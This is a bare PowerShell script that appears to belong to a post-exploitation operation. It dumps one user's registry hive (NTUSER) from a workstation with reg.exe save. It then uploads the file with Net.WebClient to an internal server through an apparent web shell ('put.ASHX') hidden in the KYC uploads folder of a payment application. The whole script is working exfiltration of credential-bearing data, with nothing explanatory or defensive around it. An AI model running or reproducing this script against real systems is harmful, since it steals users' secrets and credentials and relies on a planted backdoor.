$ErrorActionPreference='Continue'
$W='ws04'; $S='S-1-5-21-2125119760-3374649821-188723107-1122'; $P='C:\Temp\push3'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$t="$P\i237_${W}__NTUSER.hiv"
& reg.exe save "HKU\$S" $t /y 2>&1 | Out-String
if((Get-Item $t -EA 0).Length -gt 0){ try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+"i237_${W}__NTUSER.hiv",$t) | Out-Null; "UP $((Get-Item $t).Length) hive" } catch { "UPERR $($_.Exception.Message)" } } else { "HIVESAVE FAIL" }
"=== END"
